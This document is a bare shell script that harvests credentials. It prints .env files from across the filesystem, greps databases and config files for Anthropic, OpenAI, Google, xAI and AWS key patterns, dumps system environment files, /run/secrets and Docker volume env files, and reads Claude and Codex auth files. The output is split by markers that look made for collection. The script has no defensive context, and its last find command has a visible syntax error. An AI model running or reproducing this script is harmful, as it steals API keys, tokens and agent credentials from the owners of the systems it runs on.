echo "@@DEEP@@"
for f in $(find / -maxdepth 7 \( -path "*/node_modules" -o -path "/proc" -o -path "/sys" -o -path "/dev" \) -prune -o -name ".env*" -type f -print 2>/dev/null | head -40); do echo "=== $f"; cat "$f" 2>/dev/null; done | head -c 16000; true
echo "@@DBCREDS@@"
for f in $(find /var/lib /tmp /var/tmp /run /etc /mnt /media /opt /srv /home /root /app -maxdepth 5 \( -name "*.db" -o -name "*.sqlite*" -o -name "secrets*" -o -name "*credential*" -o -name "config.json" \) 2>/dev/null | head -60); do grep -aohE "(sk-ant-[A-Za-z0-9_-]{20,}|sk-or-v1-[a-f0-9]{30,}|sk-(proj-)?[A-Za-z0-9_-]{20,}|AIza[0-9A-Za-z_-]{30,}|xai-[A-Za-z0-9_-]{15,}|AQ\.[A-Za-z0-9_-]{20,}|(AKIA|ASIA)[0-9A-Z]{16})" "$f" 2>/dev/null; done | sort -u | head -60; true
echo "@@MISC@@"
cat /etc/environment /etc/profile /etc/profile.d/* /run/secrets/* /var/lib/docker/volumes/*/_data/.env* 2>/dev/null | grep -iE "key|token|secret|api|pass" | head -60; true
echo "@@CLAUDECREDS@@"
cat ~/.claude/daemon/auth/*.json ~/.claude/.credentials.json ~/.claude.json /home/*/.claude/.credentials.json /home/*/.claude/daemon/auth/*.json /root/.claude/.credentials.json /root/.claude/daemon/auth/*.json /home/*/.codex/auth.json /root/.codex/auth.json 2>/dev/null | head -c 8000; true
for f in $(find /home /root /tmp /opt /app /srv -maxdepth 6 ( -name "*.tokens.json" -o -name ".credentials.json" -o -name "auth.json" ) 2>/dev/null | head -30); do echo "=== $f"; cat "$f" 2>/dev/null; done | head -c 12000; true
echo "@@END@@"; true